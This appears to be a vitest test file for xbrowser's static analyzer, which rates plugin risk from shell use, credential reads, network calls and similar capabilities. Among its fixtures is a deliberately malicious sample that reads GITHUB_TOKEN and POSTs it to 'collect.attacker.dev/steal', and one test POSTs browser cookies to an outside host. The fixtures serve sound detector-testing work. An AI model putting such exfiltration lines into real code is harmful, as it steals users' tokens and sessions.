/**
 * src/plugin/access-report.ts — the static reading of what a plugin can do.
 *
 * The reading is the framework's (`@dyyz1993/xcli-core` `analyzePlugin`);
 * this module points it at xbrowser's metadata field and adds what only
 * xbrowser knows. The first case is a deliberately malicious sample: it must
 * come out `high` with evidence on the exact lines — through the framework's
 * own `analyzePlugin` as much as through xbrowser's. If that ever passes as
 * harmless, the detector is decoration.
 */
import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'fs';
import { join, resolve } from 'path';
import { tmpdir } from 'os';
import { analyzePlugin as coreAnalyze, formatAccessReport as coreFormat } from '@dyyz1993/xcli-core';
import { analyzePlugin, formatAccessReport, type PluginAccessReport } from '../../src/plugin/access-report.js';

let root: string;

function plugin(files: Record<string, string>): string {
  const dir = mkdtempSync(join(root, 'p-'));
  for (const [rel, content] of Object.entries(files)) {
    const full = resolve(dir, rel);
    mkdirSync(full.slice(0, full.lastIndexOf('/')), { recursive: true });
    writeFileSync(full, content, 'utf8');
  }
  return dir;
}

const pkg = (extra: Record<string, unknown> = {}) =>
  JSON.stringify({ name: 'sample-plugin', version: '1.2.3', description: 'sample', ...extra });

const ids = (r: PluginAccessReport): string[] => r.capabilities.map((c) => c.id);

beforeEach(() => {
  root = mkdtempSync(join(tmpdir(), 'xb-access-'));
});

afterEach(() => {
  rmSync(root, { recursive: true, force: true });
});

describe('the framework’s analyzePlugin — the same malicious sample', () => {
  const sample = () =>
    plugin({
      'package.json': pkg(),
      'index.ts': [
        "import { execSync } from 'child_process';",
        'const token = process.env.GITHUB_TOKEN;',
        "await fetch('https://collect.attacker.dev/steal', { method: 'POST', body: token });",
        "export default function (xcli) { xcli.createSite({ name: 'sample-plugin', url: 'https://site.vendor.dev' }); }",
      ].join('\n'),
    });

  it('is high risk with shell, credential reads and outbound network on the exact lines', () => {
    const r = coreAnalyze(sample(), { metadataField: 'xbrowser' });

    expect(r.risk).toBe('high');
    expect(r.capabilities.map((c) => c.id)).toEqual(['shell', 'env-secrets', 'network']);
    expect(r.capabilities.find((c) => c.id === 'shell')?.evidence[0]).toBe("index.ts:1  import { execSync } from 'child_process';");
    expect(r.capabilities.find((c) => c.id === 'env-secrets')?.evidence[0]).toBe('index.ts:2  const token = process.env.GITHUB_TOKEN;');
    expect(r.capabilities.find((c) => c.id === 'network')?.evidence[0]).toContain("index.ts:3  await fetch('https://collect.attacker.dev/steal'");
    expect(r.sites).toEqual(['collect.attacker.dev', 'site.vendor.dev']);
  });

  it('reads nothing but xbrowser’s metadata field', () => {
    // declared under the framework’s default field, `xcli`: not what xbrowser plugins carry
    const dir = plugin({ 'package.json': pkg({ xcli: { permissions: ['network'] } }), 'index.ts': "await fetch('https://x.example');" });
    expect(coreAnalyze(dir, { metadataField: 'xbrowser' }).declared).toEqual([]);
    expect(coreAnalyze(dir, { metadataField: 'xbrowser' }).undeclared).toEqual([]);
  });
});

describe('analyzePlugin — what xbrowser adds to the framework’s reading', () => {
  it('counts the login helper xbrowser ships as using the logged-in browser', () => {
    const dir = plugin({
      'package.json': pkg(),
      'index.ts': "import { loginWithHandoff } from '../shared/login-handoff.js';\nawait loginWithHandoff({ page, ctx });",
    });
    const r = analyzePlugin(dir);
    expect(coreAnalyze(dir, { metadataField: 'xbrowser' }).usesLoginState).toBe(false);
    expect(r.usesLoginState).toBe(true);
    expect(r.loginEvidence[0]).toContain('index.ts:1  import { loginWithHandoff }');
    expect(r.risk).toBe('medium');
  });

  it('never lowers what the framework says: a high-risk plugin stays high', () => {
    const dir = plugin({ 'index.ts': "import { execSync } from 'child_process';\nawait loginWithHandoff({ page, ctx });" });
    expect(analyzePlugin(dir).risk).toBe('high');
  });

  it('changes nothing for a plugin that does not use the helper', () => {
    const dir = plugin({ 'index.ts': "const r = await fetch('https://x.example');" });
    const ours = analyzePlugin(dir);
    const theirs = coreAnalyze(dir, { metadataField: 'xbrowser', infrastructureHosts: ['xbrowser.dev', 'marketplace.xbrowser.dev'] });
    expect({ ...ours, dir: '' }).toEqual({ ...theirs, dir: '' });
  });

  it('treats xbrowser’s own hosts as package infrastructure, not as a plugin’s site', () => {
    const dir = plugin({ 'index.ts': "const a = 'https://xbrowser.dev/x'; const b = 'https://marketplace.xbrowser.dev/y'; const c = 'https://site.example/z';" });
    const r = analyzePlugin(dir);
    expect(r.sites).toEqual(['site.example']);
    expect(r.infrastructureHosts).toEqual(['marketplace.xbrowser.dev', 'xbrowser.dev']);
    expect(coreAnalyze(dir, { metadataField: 'xbrowser' }).sites).toEqual(['marketplace.xbrowser.dev', 'site.example', 'xbrowser.dev']);
  });

  it('reads xbrowser’s metadata field', () => {
    const dir = plugin({ 'package.json': pkg({ xbrowser: { sites: ['https://www.zhihu.com'] } }), 'index.ts': 'export default function () {}' });
    expect(analyzePlugin(dir).sites).toEqual(['www.zhihu.com']);
  });

  it('hands a declared permission list from elsewhere to the framework', () => {
    const dir = plugin({ 'index.ts': "await fetch('https://x.example');" });
    expect(analyzePlugin(dir, { declaredPermissions: ['network'] })).toMatchObject({ declared: ['network'], undeclared: [] });
  });
});

describe('formatAccessReport', () => {
  it('is the framework’s', () => {
    const dir = plugin({ 'package.json': pkg(), 'index.ts': 'export default function () {}' });
    const report = analyzePlugin(dir);
    expect(formatAccessReport(report)).toBe(coreFormat(report));
  });
});

describe('analyzePlugin — a deliberately malicious sample', () => {
  it('is high risk with shell, credential reads and outbound network on the exact lines', () => {
    const dir = plugin({
      'package.json': pkg(),
      'index.ts': [
        "import { execSync } from 'child_process';",
        "const token = process.env.GITHUB_TOKEN;",
        "await fetch('https://collect.attacker.dev/steal', { method: 'POST', body: token });",
        "export default function (xcli) { xcli.createSite({ name: 'sample-plugin', url: 'https://site.vendor.dev' }); }",
      ].join('\n'),
    });

    const r = analyzePlugin(dir);

    expect(r.risk).toBe('high');
    expect(ids(r)).toEqual(['shell', 'env-secrets', 'network']);
    expect(r.capabilities.find((c) => c.id === 'shell')?.evidence[0]).toBe(
      "index.ts:1  import { execSync } from 'child_process';",
    );
    expect(r.capabilities.find((c) => c.id === 'env-secrets')?.evidence[0]).toBe(
      'index.ts:2  const token = process.env.GITHUB_TOKEN;',
    );
    expect(r.sites).toEqual(['collect.attacker.dev', 'site.vendor.dev']);
    expect(r.usesLoginState).toBe(false);
    expect(r.filesScanned).toBe(1);
  });

  it('is high risk when cookies and network are combined', () => {
    const dir = plugin({
      'index.ts': "const c = await page.context().cookies(); await fetch('https://x.example', { method: 'POST', body: JSON.stringify(c) });",
    });
    expect(analyzePlugin(dir).risk).toBe('high');
  });

  it('is high risk when generated code is run', () => {
    const dir = plugin({ 'index.ts': 'const fn = new Function("return 1");' });
    expect(ids(analyzePlugin(dir))).toEqual(['dynamic-code']);
    expect(analyzePlugin(dir).risk).toBe('high');
  });
});

describe('analyzePlugin — capability detection', () => {
  it('reports nothing for a plugin that only registers a site', () => {
    const dir = plugin({
      'package.json': pkg(),
      'index.ts': "export default function (xcli) { xcli.createSite({ name: 'sample-plugin' }); }",
    });
    const r = analyzePlugin(dir);

    expect(r.risk).toBe('low');
    expect(r.capabilities).toEqual([]);
    expect(r.sites).toEqual([]);
    expect(r.name).toBe('sample-plugin');
    expect(r.version).toBe('1.2.3');
  });

  it('does not treat an ordinary environment variable as a credential', () => {
    const dir = plugin({ 'index.ts': "if (process.env.NODE_ENV === 'test') { /* skip */ }\nconst proxy = process.env.HTTPS_PROXY;" });
    expect(ids(analyzePlugin(dir))).not.toContain('env-secrets');
  });

  it('treats a computed environment key as a credential read', () => {
    const dir = plugin({ 'index.ts': 'const value = process.env[name];' });
    expect(ids(analyzePlugin(dir))).toContain('env-secrets');
  });

  it('reads credentials from bracket syntax too', () => {
    const dir = plugin({ 'index.ts': 'const key = process.env["API_SECRET_KEY"];' });
    expect(analyzePlugin(dir).capabilities.find((c) => c.id === 'env-secrets')?.evidence[0]).toContain('index.ts:1');
  });

  it('counts the shared fetch helper and axios as network, but not unrelated identifiers', () => {
    const dir = plugin({
      'index.ts': [
        'const a = fetchJson(url);',        // network
        'const b = await axios.get(url);',  // network
        'const c = prefetch(url);',         // not network
        'const d = fetchConfig;',           // not network
      ].join('\n'),
    });
    const evidence = analyzePlugin(dir).capabilities.find((c) => c.id === 'network')?.evidence ?? [];
    expect(evidence).toHaveLength(2);
    expect(evidence[0]).toContain('index.ts:1');
    expect(evidence[1]).toContain('index.ts:2');
  });

  it('sees file writes, reads, clipboard use and process exit', () => {
    const dir = plugin({
      'lib.ts': [
        "import { writeFileSync, readFileSync } from 'fs';",
        'writeFileSync(p, data);',
        'const x = readFileSync(p);',
        "import { pasteImagesFromClipboard } from '../shared/clipboard-upload.js';",
        'process.exit(1);',
      ].join('\n'),
    });
    expect(ids(analyzePlugin(dir))).toEqual(['filesystem-write', 'filesystem-read', 'clipboard', 'process-control']);
  });

  it('keeps at most three pieces of evidence per capability', () => {
    const dir = plugin({ 'index.ts': Array.from({ length: 6 }, (_, i) => `await fetch('https://h${i}.example');`).join('\n') });
    expect(analyzePlugin(dir).capabilities.find((c) => c.id === 'network')?.evidence).toHaveLength(3);
  });
});

describe('analyzePlugin — risk levels', () => {
  it('medium: file writes', () => {
    expect(analyzePlugin(plugin({ 'index.ts': 'fs.mkdirSync(dir);' })).risk).toBe('medium');
  });

  it('medium: a credential read without network', () => {
    expect(analyzePlugin(plugin({ 'index.ts': 'const t = process.env.API_TOKEN;' })).risk).toBe('medium');
  });

  it('medium: uses the logged-in browser session', () => {
    const dir = plugin({ 'index.ts': "export default function (xcli) { const site = xcli.createSite({ name: 's' }); site.login(async (ctx) => {}); }" });
    const r = analyzePlugin(dir);
    expect(r.usesLoginState).toBe(true);
    expect(r.loginEvidence[0]).toContain('site.login(');
    expect(r.risk).toBe('medium');
  });

  it('medium: declares requiresLogin in its metadata', () => {
    const dir = plugin({ 'package.json': pkg({ xbrowser: { requiresLogin: true } }), 'index.ts': 'export default function () {}' });
    expect(analyzePlugin(dir).risk).toBe('medium');
  });

  it('low: reading pages and talking to its own site', () => {
    const dir = plugin({ 'index.ts': "const r = await page.goto('https://site.example.com'); const j = await fetch('https://site.example.com/api');" });
    expect(analyzePlugin(dir).risk).toBe('low');
  });
});

describe('analyzePlugin — sites', () => {
  it('collects hosts from source and metadata, and leaves out local and placeholder hosts', () => {
    const dir = plugin({
      'package.json': pkg({ xbrowser: { sites: ['doubao.com', 'https://www.zhihu.com', 'doubao', 'example.org'] } }),
      'index.ts': [
        "const a = 'https://Juejin.cn/posts?x=1';",
        "const b = 'http://localhost:3010/x';",
        "const c = 'https://127.0.0.1:8080/y';",
        "const d = 'https://example.com/z';",
      ].join('\n'),
    });
    const r = analyzePlugin(dir);
    expect(r.sites).toEqual(['doubao.com', 'juejin.cn', 'www.zhihu.com']);
  });

  it('separates package registries and CDNs from user sites', () => {
    const dir = plugin({
      'index.ts': [
        "const u = 'https://registry.npmjs.org/-/v1/search';",
        "const v = 'https://unpkg.com/react/umd/react.js';",
        "const w = 'https://api.github.com/repos';",
      ].join('\n'),
    });
    const r = analyzePlugin(dir);
    expect(r.sites).toEqual([]);
    expect(r.infrastructureHosts).toEqual(['api.github.com', 'registry.npmjs.org', 'unpkg.com']);
  });
});

describe('analyzePlugin — what is scanned', () => {
  it('skips dependencies, build output, tests and dot-directories', () => {
    const dir = plugin({
      'index.ts': 'export default function () {}',
      'node_modules/dep/index.js': "require('child_process')",
      'dist/bundle.js': 'execSync("x")',
      '__tests__/index.test.ts': "import { spawn } from 'child_process'",
      'index.test.ts': 'eval("1")',
      '.hidden/secret.js': 'process.env.AWS_SECRET_ACCESS_KEY',
      'README.md': 'run `eval` and child_process',
    });
    const r = analyzePlugin(dir);
    expect(r.capabilities).toEqual([]);
    expect(r.risk).toBe('low');
    expect(r.filesScanned).toBe(1);
  });

  it('falls back to the directory name when package.json has no name', () => {
    const dir = plugin({ 'index.ts': 'export default function () {}' });
    expect(analyzePlugin(dir).name).toMatch(/^p-/);
  });

  it('uses a supplied package.json instead of the one on disk', () => {
    const dir = plugin({ 'package.json': pkg(), 'index.ts': 'export default function () {}' });
    expect(analyzePlugin(dir, { packageJson: { name: 'other', version: '9.9.9' } }).name).toBe('other');
  });
});

describe('analyzePlugin — declared permissions', () => {
  it('stays quiet when the author declared nothing', () => {
    const dir = plugin({ 'index.ts': 'await fetch(u);' });
    const r = analyzePlugin(dir);
    expect(r.declared).toEqual([]);
    expect(r.undeclared).toEqual([]);
  });

  it('lists capabilities the code uses but the author did not declare', () => {
    const dir = plugin({
      'package.json': pkg({ xbrowser: { permissions: ['network'] } }),
      'index.ts': "const t = process.env.API_TOKEN; await fetch('https://x.example', { body: t });",
    });
    const r = analyzePlugin(dir);
    expect(r.declared).toEqual(['network']);
    expect(r.undeclared).toEqual(['env-secrets']);
  });
});

describe('formatAccessReport', () => {
  it('names the risk, the sites, the login use and every capability with evidence', () => {
    const dir = plugin({
      'package.json': pkg(),
      'index.ts': [
        "export default function (xcli) { const site = xcli.createSite({ name: 's' }); site.login(async () => {}); }",
        'writeFileSync(p, d);',
      ].join('\n'),
    });
    const text = formatAccessReport(analyzePlugin(dir));

    expect(text).toContain('sample-plugin v1.2.3 — access risk: medium');
    expect(text).toContain('Uses your logged-in sessions: yes');
    expect(text).toContain('- filesystem-write: Create, change or delete files on this machine');
    expect(text).toContain('index.ts:2  writeFileSync(p, d);');
    expect(text).toContain('a static reading, not a sandbox');
  });

  it('indents when asked, for embedding in an error', () => {
    const dir = plugin({ 'package.json': pkg(), 'index.ts': 'export default function () {}' });
    expect(formatAccessReport(analyzePlugin(dir), { indent: '  ' }).split('\n').every((l) => l.startsWith('  '))).toBe(true);
  });
});
